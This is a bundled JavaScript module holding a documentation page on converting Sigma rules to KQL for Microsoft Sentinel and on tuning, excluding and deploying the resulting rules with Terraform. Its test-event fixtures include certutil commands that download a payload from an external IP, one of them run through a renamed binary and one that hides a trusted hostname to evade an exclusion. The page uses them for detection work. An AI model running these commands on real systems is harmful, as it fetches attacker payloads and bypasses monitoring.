var e=`---
icon: microsoft
title: Microsoft Sentinel
description: Pick the right Kusto pipeline for Sentinel, then schedule, tune and suppress the analytics rules it produces.
badges: ["kusto", "sentinel_asim", "analytics rules"]
---

Before converting a rule, check whether the events are in Microsoft Sentinel or [Defender XDR](/docs/defender). Both use KQL (Kusto Query Language) in the same portal, but you'll need a different Sigma pipeline for each.

Sentinel queries a Log Analytics workspace containing the sources you connect. Defender XDR queries Defender's own telemetry. The tables available to your rule differ, as do retention, costs and schedules.

> [!TIP] Page summary
> - Convert with the pipeline that fits the tables. \`sentinel_asim\` is for mixed EDR (endpoint detection and response) data:
>   \`\`\`bash
>   sigma convert -t kusto -p microsoft_xdr rules/   # Defender tables
>   sigma convert -t kusto -p sentinel_asim rules/   # mixed EDR data
>   sigma convert -t kusto -p azure_monitor rules/   # service: security only
>   \`\`\`
> - Add an \`ingestion_time()\` filter, and set the lookup period to the measured ingestion delay plus the frequency.
> - Keep permanent exclusions in Sigma filters, and use watchlists and automation rules only for lists that change often.

## Two data stores

| | Defender XDR advanced hunting | Microsoft Sentinel |
|---|---|---|
| Data | Defender's own tables, such as \`DeviceProcessEvents\` | Any connected source, such as \`SecurityEvent\`, \`Event\` (Sysmon), \`Syslog\` and \`CommonSecurityLog\`, plus Defender tables you stream in |
| Time column | \`Timestamp\` | \`TimeGenerated\` |
| History | 30 days, or 90 days for supported tables with an eligible licence | 90 days in the analytics tier by default, up to 2 years, and up to 12 years in the data lake tier |
| Cost | Included in the Defender licence | Charged per GB you ingest into the analytics tier |
| Rule types | Custom detection rules, from continuous to every 24 hours, or every 5 minutes to 14 days on Sentinel tables | Scheduled rules (every 5 minutes to every 14 days) and NRT rules (every minute) |
| Sigma pipeline | \`microsoft_xdr\` | \`sentinel_asim\` or \`azure_monitor\`, or \`microsoft_xdr\` for streamed Defender tables |

Microsoft now [recommends custom detections](https://learn.microsoft.com/en-us/azure/sentinel/compare-analytics-rules-custom-detections) for new rules on both stores, and existing analytics rules keep running. Sentinel leaves the Azure portal after [31 March 2027](https://www.helpnetsecurity.com/2026/01/30/microsoft-transitioning-sentinel-to-defender-timeline/). The [data lake tier](https://learn.microsoft.com/en-us/azure/sentinel/datalake/sentinel-lake-overview) is cheap, but analytics rules can't read it. Before you drop a table to save on ingestion, check which rules depend on it. They'll lose their source of events.

Before you drop an event ID with an ingestion-time [filter transformation](https://learn.microsoft.com/en-us/azure/sentinel/transformation-filter-split), ask your rule folder which IDs it needs. The hand-written command below converts every rule and counts the IDs in the output, single values and lists alike, so a reviewer can see which rules stop working without 5156 from \`SecurityEvent\`.

\`\`\`bash
sigma convert -t kusto -p azure_monitor rules/ | grep -oE 'EventID (==|in~?) \\(?[0-9", ]+' | sort | uniq -c
\`\`\`

<Cards>
<Card href="/docs/coverage/log-costs">Billed size per event ID, and what each tier takes away from a rule.</Card>
</Cards>

> [!TIP] Port queries between the two stores
> Write two pipelines for Entra fields. The same sign-in reads differently in Sentinel and Advanced Hunting. Matt Zorich's [Sentinel vs Advanced Hunting table](https://github.com/reprise99/Sentinel-Queries/blob/main/Sentinel%20vs%20Advanced%20Hunting/README.md) shows Sentinel splitting interactive and non-interactive sign-ins across \`SigninLogs\` and \`AADNonInteractiveUserSignInLogs\`, while Advanced Hunting keeps both in one table and tells them apart by \`LogonType\`. That table is now [\`EntraIdSignInEvents\`](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-entraidsigninevents-table), which replaced \`AADSignInEventsBeta\` in October 2026. \`UserPrincipalName\` becomes \`AccountUpn\`, \`ResultType\` becomes \`ErrorCode\`, and \`ConditionalAccessStatus\` turns from \`"success"\` into \`"0"\`.

> [!FIELD] Microsoft, 2021
> A 30-day hunting window would have held none of the initial access in SolarWinds. Microsoft concluded that a [protracted operation](https://www.microsoft.com/en-us/security/blog/2021/01/20/deep-dive-into-the-solorigate-second-stage-activation-from-sunburst-to-teardrop-and-raindrop/) like it needs months of history to investigate. Stream the Defender tables your rules and hunts use into a store that keeps them longer.

## Choosing a pipeline

The three [pipelines](/docs/data-quality/field-mapping) in the [Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto) differ in the tables they target. The \`microsoft_xdr\` pipeline targets Defender's \`Device*\` tables. The \`sentinel_asim\` pipeline targets [ASIM](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent) functions such as \`imProcessCreate\`, which merge Sysmon, Security events, Defender and other EDRs into one schema. The \`azure_monitor\` pipeline targets the \`SecurityEvent\` table.

Use \`microsoft_xdr\` wherever the data is Defender's, including streamed tables in Sentinel. Choose \`sentinel_asim\` only when several sensors feed process data, after testing each parser you rely on. Microsoft argues for ASIM because a rule keeps working when the sensor changes. The counter-argument is that ASIM normalises column names while their meaning can still differ between sources, and parser functions cost more at query time. Keep \`azure_monitor\` for \`service: security\` rules.

> [!WARNING] azure_monitor sends Sysmon events to SecurityEvent
> A Sysmon registry rule converted with \`azure_monitor\` can't match. The pipeline maps every Windows category, including file, registry and network events, to \`SecurityEvent\`, while Sysmon data from the Azure Monitor Agent goes to the \`Event\` table, where the [ASIM Sysmon parser](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimProcessEvent/Parsers/ASimProcessCreateMicrosoftSysmon.yaml) reads it.

## The missing column

Original file names catch [renamed binaries](/docs/deeper/renamed). A rule that drops the field misses them. Defender stores the name in \`ProcessVersionInfoOriginalFileName\` and event 4688 has no such field. ASIM has \`TargetProcessFileOriginalName\`, yet \`sentinel_asim\` maps \`OriginalFileName\` to \`TargetProcessFilename\` and then rejects it.

Before reading on, try to make the rule below convert for \`kusto@sentinel_asim\` without losing the renamed copy. Deleting the \`OriginalFileName\` line makes it convert, but watch the events.

\`\`\`sigma live tutorial targets="kusto@microsoft_xdr,kusto@sentinel_asim,kusto@azure_monitor" fails="kusto@sentinel_asim,kusto@azure_monitor" focus="6-8" [Exercise]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload from an external IP with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads the same payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "A user verifies a certificate file with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -verify cert.cer"}
]
\`\`\`

> [!SUCCESS]- Show the answer
> Leave the rule alone and fix the field name in a pipeline. The lowest \`priority\` runs first, so a pipeline with priority 5 renames the field before \`sentinel_asim\` checks it. The \`asim_original_file_name.yml\` tab below has the whole file, and [sigma-cli](https://github.com/SigmaHQ/sigma-cli) takes the same one.
>
> \`\`\`bash
> sigma convert -t kusto -p sentinel_asim -p pipelines/asim_original_file_name.yml rules/
> \`\`\`

\`\`\`sigma live targets="kusto@sentinel_asim" open="pipeline" focus="6-8" [Solution]
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload from an external IP with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": true, "_note": "An attacker downloads the same payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "A user verifies a certificate file with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -verify cert.cer"}
]
\`\`\`
\`\`\`yaml pipeline target="kusto@sentinel_asim" focus="2,7"
name: ASIM original file name
priority: 5
transformations:
  - id: asim_original_file_name
    type: field_name_mapping
    mapping:
      OriginalFileName: TargetProcessFileOriginalName
\`\`\`

> [!WARNING] Same column name, different meaning
> On Sysmon data you still miss the renamed copy. The Sysmon parser puts the original file name into \`TargetProcessFilename\`. In the [Azure-Sentinel parsers](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent/Parsers), only the Defender parser fills \`TargetProcessFileOriginalName\`.

## Known limits

Look for the features that convert without an error and then give wrong results, such as IPv6 ranges and \`Initiated\`. The table was reproduced with the backend version these docs use.

| Rule feature | \`microsoft_xdr\` | \`sentinel_asim\` | \`azure_monitor\` |
|---|---|---|---|
| \`process_access\` category | Error, no table | Error, no table | Error, no table |
| Correlation rules | Not supported | Not supported | Not supported |
| \`Computer\` field | Error, no mapping | Error, maps to \`DvcHostname\`, then rejects it | Works |
| IPv6 in \`cidr\` | Uses \`ipv4_is_in_range\` | Uses \`ipv4_is_in_range\` | Uses \`ipv4_is_in_range\` |
| \`Initiated\` (Sysmon network) | Dropped without warning | Becomes \`NetworkDirection =~ "true"\` | Dropped without warning |

\`\`\`sigma live targets="kusto@microsoft_xdr,kusto@sentinel_asim,kusto@azure_monitor" focus="7-11" [Network limits]
title: Outbound to a watched range
logsource:
  product: windows
  category: network_connection
detection:
  selection:
    Initiated: 'true'
    DestinationIp|cidr:
      - '203.0.113.0/24'
      - '2001:db8::/32'
    DestinationPort: 443
  condition: selection
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A host opens an outbound HTTPS connection to an IPv4 address", "Initiated": "true", "DestinationIp": "203.0.113.25", "DestinationPort": 443},
  {"_expect": true, "_note": "A host opens an outbound HTTPS connection to an IPv6 address", "Initiated": "true", "DestinationIp": "2001:db8::25", "DestinationPort": 443},
  {"_expect": false, "_note": "A remote client connects inbound to this host on port 443", "Initiated": "false", "DestinationIp": "203.0.113.25", "DestinationPort": 443}
]
\`\`\`

The IPv6 range matches nothing in all three queries until you change it to \`ipv6_is_in_range\` by hand. The events pass because they test the Sigma logic. The Defender and \`SecurityEvent\` queries lose the direction check and return inbound connections too. ASIM compares it with \`"true"\`, while the [ASIM Defender parser](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimNetworkSession/Parsers/ASimNetworkSessionMicrosoft365Defender.yaml) only writes \`Outbound\`, \`Inbound\`, \`Listen\` or \`Unknown\`. For \`Computer\` on Defender, a sigma-cli pipeline with a priority below 10 that maps it to \`DeviceName\` fixes the error.

## Schedule and late events

A scheduled rule runs every 5 minutes to 14 days (the frequency) and reads up to 14 days of data (the period). Sentinel applies the period as the time range, so you don't need a time filter in the converted query.

| Frequency | Period | Result |
|---|---|---|
| 1 hour | 30 minutes | Half of every hour goes unsearched |
| 1 hour | 1 hour | Complete, unless events arrive late |
| 1 hour | 2 hours | Late events are caught, but most events alert twice |
| 1 day | 8 days | A baseline, as in Microsoft's [Excessive Windows Logon Failures](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Windows%20Security%20Events/Analytic%20Rules/ExcessiveLogonFailures.yaml) |

Sentinel delays each run by five minutes, and an event later than that falls behind its window for good. Microsoft's [ingestion delay guide](https://learn.microsoft.com/en-us/azure/sentinel/ingestion-delay) has you read a wider window by \`TimeGenerated\` and alert only on rows that arrived since the last run, the same fix [late events](/docs/time#late-events) describes for every SIEM.

\`\`\`kusto [Hand-written: ingestion-time window]
let ingestion_delay = 10m;
let rule_look_back = 5m;
SecurityEvent
| where TimeGenerated >= ago(ingestion_delay + rule_look_back)
| where ingestion_time() > ago(rule_look_back)
| where EventID == 4625 and LogonType == 3
\`\`\`

Set your rule's period to at least \`ingestion_delay + rule_look_back\`, 15 minutes here, and the frequency to \`rule_look_back\`. With a shorter period, Sentinel doesn't hand the query the late rows the filter exists to catch. Measure \`ingestion_delay\`, since one slow collector sets the value for the whole rule.

\`\`\`kusto [Hand-written: measure ingestion delay]
SecurityEvent
| where TimeGenerated > ago(1d)
| extend delay = ingestion_time() - TimeGenerated
| summarize p95 = percentile(delay, 95), worst = max(delay) by Computer
| order by p95 desc
\`\`\`

Save [NRT rules](https://learn.microsoft.com/en-us/azure/sentinel/near-real-time-rules) for detections where minutes matter, such as a cleared Security log. Sentinel allows [50 enabled NRT rules](https://learn.microsoft.com/en-us/azure/sentinel/sentinel-service-limits). They run every minute on rows ingested in the previous minute.

## Filters or watchlists

Before you schedule, run the converted query over 14 days and group by host, parent and command line. Each benign pattern you find becomes an exclusion. Detection-as-code teams keep exclusions in [Sigma filters](/docs/filtering), reviewed and tested with the rule, while SOC (security operations centre) teams tend to prefer [watchlists](https://learn.microsoft.com/en-us/azure/sentinel/watchlists-queries), which analysts edit in the portal.

Keep structural exclusions, such as a build agent that fetches its certificate revocation list (CRL) daily, in Sigma filters. Use watchlists for lists that change weekly and that other teams own, such as approved scanners. A pipeline adds the watchlist check to every converted query.

\`\`\`sigma live targets="kusto@azure_monitor" [Watchlist exclusion]
title: Certutil download from cmd
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  parent:
    ParentImage|endswith: '\\cmd.exe'
  condition: img and cli and parent
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "A user verifies a certificate file with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -verify cert.cer", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
\`\`\`
\`\`\`yaml pipeline focus="8"
name: Watchlist allowlist
priority: 100
postprocessing:
  - id: watchlist_allowlist
    type: simple_template
    template: |-
      {query}
      | where Computer !in (_GetWatchlist('CertutilAllowedHosts') | project SearchKey)
\`\`\`

The watchlist check runs in Sentinel, so these test events don't exercise it. Match on \`SearchKey\`, which Microsoft recommends for speed.

## Narrow exclusions

An attacker can hide behind a loose exclusion. The filter below silences a build agent that downloads a CRL from the internal PKI server. Before reading on, try to fix the filter so that the third event alerts again while the build agent stays quiet. The attacker added the PKI hostname to its own URL as a query string.

\`\`\`sigma live tutorial targets="kusto@azure_monitor,kusto@microsoft_xdr,kusto@sentinel_asim" [Exercise]
title: Certutil download
id: 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload from an external IP", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "The build agent fetches a certificate revocation list from the internal PKI", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://pki.contoso.com/crl/root.crl root.crl", "ParentImage": "C:\\\\BuildAgent\\\\bin\\\\Agent.Worker.exe"},
  {"_expect": true, "_note": "An attacker hides the PKI hostname in the query string of a download", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe?x=pki.contoso.com a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-9"
title: Build agent CRL downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
  selection:
    CommandLine|contains: 'pki.contoso.com'
  condition: not selection
\`\`\`

> [!SUCCESS]- Show the answer
> The filter matches the hostname anywhere. Tie the exclusion to the build agent's full path as parent and to a URL that starts with the PKI server, so the attacker's command from \`cmd.exe\` alerts again.

\`\`\`sigma live targets="kusto@azure_monitor,kusto@microsoft_xdr,kusto@sentinel_asim" [Solution]
title: Certutil download
id: 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
logsource:
  product: windows
  category: process_creation
detection:
  img:
    Image|endswith: '\\certutil.exe'
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload from an external IP", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
  {"_expect": false, "_note": "The build agent fetches a certificate revocation list from the internal PKI", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://pki.contoso.com/crl/root.crl root.crl", "ParentImage": "C:\\\\BuildAgent\\\\bin\\\\Agent.Worker.exe"},
  {"_expect": true, "_note": "An attacker hides the PKI hostname in the query string of a download", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache -f http://203.0.113.10/a.exe?x=pki.contoso.com a.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-10"
title: Build agent CRL downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 6c2f0a51-3d7e-4b8a-9f61-2b4d8e7c1a90
  selection:
    ParentImage: 'C:\\BuildAgent\\bin\\Agent.Worker.exe'
    CommandLine|contains: ' http://pki.contoso.com/'
  condition: not selection
\`\`\`

The filter uses \`ParentImage\` and \`CommandLine\`, which every Kusto pipeline maps. A \`Computer\` filter fails on two of them, as [known limits](#known-limits) shows.

> [!FIELD] Microsoft, 2020
> Exclude the specific actions of a trusted tool, as SUNBURST ran inside a [trusted, signed SolarWinds DLL](https://www.microsoft.com/en-us/security/blog/2020/12/18/analyzing-solorigate-the-compromised-dll-file-that-started-a-sophisticated-cyberattack-and-how-microsoft-defender-helps-protect/). An exclusion for "anything the monitoring server runs" would have hidden SUNBURST too.

## Incidents and automation

| Setting | Recommendation |
|---|---|
| [Automation rules](https://learn.microsoft.com/en-us/azure/sentinel/false-positives) | Use them for temporary noise such as a pentest, with an expiry date and a tag like \`auto-closed: pentest-2026-q4\`. Don't use them for permanent exceptions, which belong in the rule's history. |
| [Entity mapping](https://learn.microsoft.com/en-us/azure/sentinel/map-data-fields-to-entities) | Sigma has no entities. Map \`Computer\` and \`Account\` for \`SecurityEvent\`, or \`DeviceName\` and \`AccountName\` for Defender tables. |
| Event grouping | One alert per row, after a \`summarize ... by Computer\` in the query, so each alert is one host. Raw rows hit the cap of 150 alerts a run and flood the queue, while one alert per run mixes every host into one alert that host grouping can't split. |
| Alert grouping | Group the per-host alerts into incidents by the mapped host, so a rule firing on many hosts opens one incident per host and stands out. |

\`\`\`yaml [Hand-written: entity mappings in a rule template]
entityMappings:
  - entityType: Host
    fieldMappings:
      - identifier: FullName
        columnName: Computer
  - entityType: Account
    fieldMappings:
      - identifier: FullName
        columnName: Account
\`\`\`

Read Microsoft's 2,000+ templates in [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) for their settings, even when you write the logic in Sigma. \`queryFrequency\`, \`queryPeriod\`, \`entityMappings\` and \`kind\` all appear there.

## Deploy with Terraform

The azurerm provider's [\`azurerm_sentinel_alert_rule_scheduled\`](https://github.com/hashicorp/terraform-provider-azurerm/blob/main/website/docs/r/sentinel_alert_rule_scheduled.html.markdown) resource holds each setting on this page: the schedule, the ingestion-time filter, event grouping, entity mapping and incident grouping. A \`template\` postprocessing step in a sigma-cli pipeline wraps each converted query in that resource, so your folder of rules becomes a folder of \`.tf\` files that \`terraform plan\` shows you in review.

\`\`\`yaml [sentinel-tf.yml]
name: Sentinel scheduled rule
priority: 100
postprocessing:
  - id: sentinel_terraform
    type: template
    template: |-
      resource "azurerm_sentinel_alert_rule_scheduled" "r_{{ rule.id | string | replace('-', '_') }}" {
        name                       = "{{ rule.id }}"
        log_analytics_workspace_id = var.workspace_id
        display_name               = "{{ rule.title }}"
        severity                   = "{{ rule.level.name | capitalize }}"
        query_frequency            = "PT5M"
        query_period               = "PT15M"
        query                      = <<-KQL
          {{ query | indent(4) }}
          | where ingestion_time() > ago(5m)
          | summarize Events = count(), FirstSeen = min(TimeGenerated) by Computer
        KQL
        event_grouping {
          aggregation_method = "AlertPerResult"
        }
        entity_mapping {
          entity_type = "Host"
          field_mapping {
            identifier  = "FullName"
            column_name = "Computer"
          }
        }
        incident {
          create_incident_enabled = true
          grouping {
            entity_matching_method = "Selected"
            by_entities            = ["Host"]
            lookback_duration      = "PT1H"
          }
        }
      }
\`\`\`

The failed network logon rule below raises one alert per host, as its \`summarize\` gives one row for each. It's the output of \`sigma convert -t kusto -p azure_monitor -p sentinel-tf.yml\`, and its 15-minute period is the ten-minute ingestion delay plus the five-minute frequency.

\`\`\`hcl [sigma-cli output]
resource "azurerm_sentinel_alert_rule_scheduled" "r_3a5b7c9d_1e2f_4a6b_8c0d_2e4f6a8b0c1d" {
  name                       = "3a5b7c9d-1e2f-4a6b-8c0d-2e4f6a8b0c1d"
  log_analytics_workspace_id = var.workspace_id
  display_name               = "Failed network logons"
  severity                   = "Medium"
  query_frequency            = "PT5M"
  query_period               = "PT15M"
  query                      = <<-KQL
    SecurityEvent
    | where EventID == 4625 and LogonType == 3
    | where ingestion_time() > ago(5m)
    | summarize Events = count(), FirstSeen = min(TimeGenerated) by Computer
  KQL
  event_grouping {
    aggregation_method = "AlertPerResult"
  }
  entity_mapping {
    entity_type = "Host"
    field_mapping {
      identifier  = "FullName"
      column_name = "Computer"
    }
  }
  incident {
    create_incident_enabled = true
    grouping {
      entity_matching_method = "Selected"
      by_entities            = ["Host"]
      lookback_duration      = "PT1H"
    }
  }
}
\`\`\`

The rule ID becomes the resource name, so the Terraform address stays the same when someone renames a rule's title. Move the period and the delay into the pipeline's \`vars\` once you run more than one schedule.

## References

- [pySigma Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto)
- [Terraform azurerm: azurerm_sentinel_alert_rule_scheduled](https://github.com/hashicorp/terraform-provider-azurerm/blob/main/website/docs/r/sentinel_alert_rule_scheduled.html.markdown)
- [Azure-Sentinel repository](https://github.com/Azure/Azure-Sentinel)
- [Azure-Sentinel: ASIM process event parsers](https://github.com/Azure/Azure-Sentinel/tree/master/Parsers/ASimProcessEvent)
- [Azure-Sentinel: ASIM network session parser for Defender](https://github.com/Azure/Azure-Sentinel/blob/master/Parsers/ASimNetworkSession/Parsers/ASimNetworkSessionMicrosoft365Defender.yaml)
- [Azure-Sentinel: Excessive Windows Logon Failures template](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Windows%20Security%20Events/Analytic%20Rules/ExcessiveLogonFailures.yaml)
- [Microsoft Learn: Compare analytics rules and custom detections](https://learn.microsoft.com/en-us/azure/sentinel/compare-analytics-rules-custom-detections)
- [Microsoft Learn: Log retention plans in Microsoft Sentinel](https://learn.microsoft.com/en-us/azure/sentinel/log-plans)
- [Microsoft Learn: Microsoft Sentinel data lake](https://learn.microsoft.com/en-us/azure/sentinel/datalake/sentinel-lake-overview)
- [Microsoft Learn: Scheduled analytics rules](https://learn.microsoft.com/en-us/azure/sentinel/scheduled-rules-overview)
- [Microsoft Learn: Near-real-time rules](https://learn.microsoft.com/en-us/azure/sentinel/near-real-time-rules)
- [Microsoft Learn: Handle ingestion delay in scheduled analytics rules](https://learn.microsoft.com/en-us/azure/sentinel/ingestion-delay)
- [Microsoft Learn: Build queries with watchlists](https://learn.microsoft.com/en-us/azure/sentinel/watchlists-queries)
- [Microsoft Learn: Handle false positives](https://learn.microsoft.com/en-us/azure/sentinel/false-positives)
- [Microsoft Learn: Map data fields to entities](https://learn.microsoft.com/en-us/azure/sentinel/map-data-fields-to-entities)
- [Microsoft Learn: Service limits for Microsoft Sentinel](https://learn.microsoft.com/en-us/azure/sentinel/sentinel-service-limits)
- [Help Net Security: New timeline for the Sentinel transition](https://www.helpnetsecurity.com/2026/01/30/microsoft-transitioning-sentinel-to-defender-timeline/)
- [Microsoft: Solorigate second-stage activation](https://www.microsoft.com/en-us/security/blog/2021/01/20/deep-dive-into-the-solorigate-second-stage-activation-from-sunburst-to-teardrop-and-raindrop/)
- [Microsoft: Analyzing Solorigate](https://www.microsoft.com/en-us/security/blog/2020/12/18/analyzing-solorigate-the-compromised-dll-file-that-started-a-sophisticated-cyberattack-and-how-microsoft-defender-helps-protect/)
- [Matt Zorich: Sentinel vs Advanced Hunting](https://github.com/reprise99/Sentinel-Queries/blob/main/Sentinel%20vs%20Advanced%20Hunting/README.md)
- [Microsoft Learn: Transform data using filter and split](https://learn.microsoft.com/en-us/azure/sentinel/transformation-filter-split)
- [NVISO: Reducing Microsoft Sentinel costs without compromising detection, part 2](https://blog.nviso.eu/2026/07/07/reducing-microsoft-sentinel-costs-without-compromising-detection-part-2-the-firewall-quest/)
- [ASD's ACSC: Best practices for event logging and threat detection](https://www.cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
`;export{e as default};
//# sourceMappingURL=sentinel-BipU6Hpv.js.map